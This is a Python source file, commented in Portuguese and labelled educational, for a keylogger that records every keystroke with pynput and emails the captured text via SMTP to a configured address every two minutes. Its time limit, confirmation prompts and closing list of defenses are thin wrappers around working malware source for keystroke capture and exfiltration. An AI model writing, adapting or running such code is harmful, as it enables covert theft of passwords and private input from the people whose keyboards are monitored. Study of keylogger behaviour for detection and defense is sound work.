"""
KEYLOGGER COM ENVIO POR EMAIL - FINS EDUCACIONAIS
================================================
Demonstra como keyloggers transmitem dados capturados.
Configure as credenciais antes de executar.
"""

from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import datetime
import time
import sys

# ==================== CONFIGURAÇÕES ====================
# ⚠️ IMPORTANTE: Configure estas variáveis antes de usar!

# Configurações de Email (use uma conta de teste!)
SMTP_SERVER = "smtp.gmail.com"  # Gmail, pode mudar
SMTP_PORT = 587
EMAIL_FROM = "seu_email_teste@gmail.com"  # ← ALTERAR
EMAIL_PASSWORD = "sua_senha_de_app"       # ← ALTERAR (App Password!)
EMAIL_TO = "destinatario@example.com"     # ← ALTERAR

# Configurações de Captura
LOG_FILE = "keylog_email.txt"
SEND_INTERVAL = 120  # Enviar a cada 2 minutos (para teste)
MAX_DURATION = 300   # Máximo 5 minutos de execução
# =======================================================

class KeyloggerWithEmail:
    """Keylogger que envia logs por email periodicamente"""
    
    def __init__(self):
        self.log_file = LOG_FILE
        self.buffer = []
        self.start_time = time.time()
        self.last_send_time = time.time()
        self.email_count = 0
        
    def get_timestamp(self):
        """Retorna timestamp formatado"""
        return datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    def write_to_buffer(self, text):
        """Adiciona ao buffer de captura"""
        self.buffer.append(text)
    
    def write_to_file(self, text):
        """Escreve no arquivo de log"""
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(text)
        except Exception as e:
            print(f"[✗] Erro ao escrever no arquivo: {e}")
    
    def send_email(self, content):
        """Envia log por email"""
        try:
            # Configurar mensagem
            msg = MIMEMultipart()
            msg['From'] = EMAIL_FROM
            msg['To'] = EMAIL_TO
            msg['Subject'] = f"Keylog Report - {self.get_timestamp()}"
            
            # Corpo do email
            body = f"""
═══════════════════════════════════════════════════
KEYLOGGER REPORT (SIMULAÇÃO EDUCACIONAL)
═══════════════════════════════════════════════════

Timestamp: {self.get_timestamp()}
Report #: {self.email_count + 1}
Duration: {time.time() - self.start_time:.2f} seconds

CAPTURED KEYS:
───────────────────────────────────────────────────
{content}
───────────────────────────────────────────────────

⚠️ Este é um TESTE educacional.
Em um ataque real, este email seria enviado
de forma furtiva para o atacante.

═══════════════════════════════════════════════════
"""
            
            msg.attach(MIMEText(body, 'plain'))
            
            # Enviar via SMTP
            with smtplib.SMTP(SMTP_SERVER, SMTP_PORT) as server:
                server.starttls()
                server.login(EMAIL_FROM, EMAIL_PASSWORD)
                server.send_message(msg)
            
            self.email_count += 1
            print(f"[✓] Email #{self.email_count} enviado com sucesso!")
            return True
            
        except smtplib.SMTPAuthenticationError:
            print("[✗] Erro de autenticação! Verifique email/senha.")
            print("[!] Para Gmail, use 'Senhas de App':")
            print("    https://myaccount.google.com/apppasswords")
            return False
            
        except Exception as e:
            print(f"[✗] Erro ao enviar email: {e}")
            return False
    
    def check_and_send(self):
        """Verifica se deve enviar email"""
        current_time = time.time()
        elapsed_since_send = current_time - self.last_send_time
        
        if elapsed_since_send >= SEND_INTERVAL and self.buffer:
            content = ''.join(self.buffer)
            
            # Salva no arquivo também
            self.write_to_file(content)
            
            # Envia por email
            if self.send_email(content):
                self.buffer = []  # Limpa buffer após envio
                self.last_send_time = current_time
    
    def on_press(self, key):
        """Callback de tecla pressionada"""
        # Verifica timeout
        elapsed = time.time() - self.start_time
        if elapsed > MAX_DURATION:
            print(f"\n[!] Tempo máximo ({MAX_DURATION}s) atingido. Parando...")
            return False
        
        try:
            # Teclas alfanuméricas
            if hasattr(key, 'char') and key.char is not None:
                self.write_to_buffer(key.char)
                
        except AttributeError:
            # Teclas especiais
            key_name = str(key).replace('Key.', '')
            
            special_keys = {
                'space': ' ',
                'enter': '\n',
                'tab': '\t',
                'backspace': '[BS]',
                'shift': '',
                'shift_r': '',
                'ctrl_l': '',
                'ctrl_r': '',
                'alt_l': '',
                'alt_r': '',
                'esc': '[ESC]'
            }
            
            if key_name in special_keys:
                self.write_to_buffer(special_keys[key_name])
            else:
                self.write_to_buffer(f'[{key_name}]')
            
            # ESC para parar
            if key_name == 'esc':
                print("\n[!] ESC pressionado. Parando...")
                return False
        
        # Verifica se deve enviar email
        self.check_and_send()
    
    def start(self):
        """Inicia captura"""
        # Cabeçalho inicial
        header = f"""
{'='*60}
KEYLOGGER COM EMAIL - INÍCIO DA SESSÃO
Data/Hora: {self.get_timestamp()}
Intervalo de envio: {SEND_INTERVAL} segundos
Duração máxima: {MAX_DURATION} segundos
{'='*60}

"""
        self.write_to_file(header)
        
        print(f"""
╔═══════════════════════════════════════════════════════════╗
║       KEYLOGGER COM EMAIL - CAPTURA INICIADA              ║
╚═══════════════════════════════════════════════════════════╝

[✓] Capturando teclas...
[→] Log local: {self.log_file}
[→] Email destino: {EMAIL_TO}
[→] Enviando a cada: {SEND_INTERVAL} segundos
[→] Duração máxima: {MAX_DURATION} segundos
[!] Pressione ESC para parar

Digite algo para testar:
""")
        
        # Listener de teclado
        with keyboard.Listener(on_press=self.on_press) as listener:
            listener.join()
        
        self.stop()
    
    def stop(self):
        """Finaliza captura e envia último lote"""
        # Envia último buffer se tiver algo
        if self.buffer:
            content = ''.join(self.buffer)
            self.write_to_file(content)
            self.send_email(content)
        
        elapsed = time.time() - self.start_time
        
        # Rodapé
        footer = f"""

{'='*60}
FIM DA SESSÃO
Duração total: {elapsed:.2f} segundos
Emails enviados: {self.email_count}
{'='*60}
"""
        self.write_to_file(footer)
        
        print(f"""
\n{'='*60}
╔══════════════════════════════════════════════════════════╗
║              ✅ CAPTURA FINALIZADA                        ║
╚══════════════════════════════════════════════════════════╝

📊 Estatísticas:
    • Duração: {elapsed:.2f} segundos
    • Emails enviados: {self.email_count}
    • Log salvo em: {self.log_file}

📧 Emails de Transmissão:
Em um ataque real:
    ✓ Enviaria para servidor do atacante
    ✓ Usaria criptografia para ocultar conteúdo
    ✓ Ocultaria remetente e destinatário
    ✓ Apagaria evidências locais

🛡️ Defesas Demonstradas:
    • Detecção: Monitorar conexões SMTP
    • Prevenção: Firewall bloquear portas suspeitas
    • Mitigação: MFA torna senha roubada inútil

⚠️ Para Gmail, certifique-se de usar Senha de App:
    https://myaccount.google.com/apppasswords
{'='*60}
""")

def validate_config():
    """Valida configurações antes de executar"""
    errors = []
    
    if EMAIL_FROM == "seu_email_teste@gmail.com":
        errors.append("EMAIL_FROM não configurado")
    
    if EMAIL_PASSWORD == "sua_senha_de_app":
        errors.append("EMAIL_PASSWORD não configurada")
    
    if EMAIL_TO == "destinatario@example.com":
        errors.append("EMAIL_TO não configurado")
    
    if errors:
        print("\n❌ ERRO DE CONFIGURAÇÃO:")
        for error in errors:
            print(f"   • {error}")
        print("\n[!] Edite o arquivo e configure as variáveis no topo.")
        print("[!] Para Gmail, use Senhas de App (App Passwords):")
        print("    https://myaccount.google.com/apppasswords\n")
        return False
    
    return True

def main():
    """Função principal"""
    print("""
╔═══════════════════════════════════════════════════════════╗
║     KEYLOGGER COM EMAIL - FINS EDUCACIONAIS APENAS        ║
║                      ⚠️  ATENÇÃO  ⚠️                        ║
╚═══════════════════════════════════════════════════════════╝

Este programa demonstra como keyloggers transmitem dados.
Execute APENAS em ambiente controlado!

Recursos demonstrados:
   • Captura de teclas em buffer
   • Envio periódico por email (SMTP)
   • Transmissão furtiva de dados
   • Técnicas de evasão

⚠️ Configuração necessária:
   1. Configure EMAIL_FROM, EMAIL_PASSWORD, EMAIL_TO
   2. Para Gmail, use Senha de App (App Password)
   3. Execute em ambiente isolado
    """)
    
    # Validar configurações
    if not validate_config():
        sys.exit(1)
    
    # Confirmação de segurança
    confirm = input("\n[?] Configurações OK. Está em ambiente seguro? (sim/não): ").lower()
    if confirm != 'sim':
        print("[!] Operação cancelada.")
        sys.exit(0)
    
    confirm2 = input("[?] Tem certeza que deseja continuar? (sim/não): ").lower()
    if confirm2 != 'sim':
        print("[!] Operação cancelada.")
        sys.exit(0)
    
    # Iniciar keylogger
    keylogger = KeyloggerWithEmail()
    
    try:
        keylogger.start()
    except KeyboardInterrupt:
        print("\n[!] Interrompido pelo usuário (Ctrl+C)")
        keylogger.stop()
    except Exception as e:
        print(f"\n[✗] Erro: {e}")
        keylogger.stop()

if __name__ == "__main__":
    main()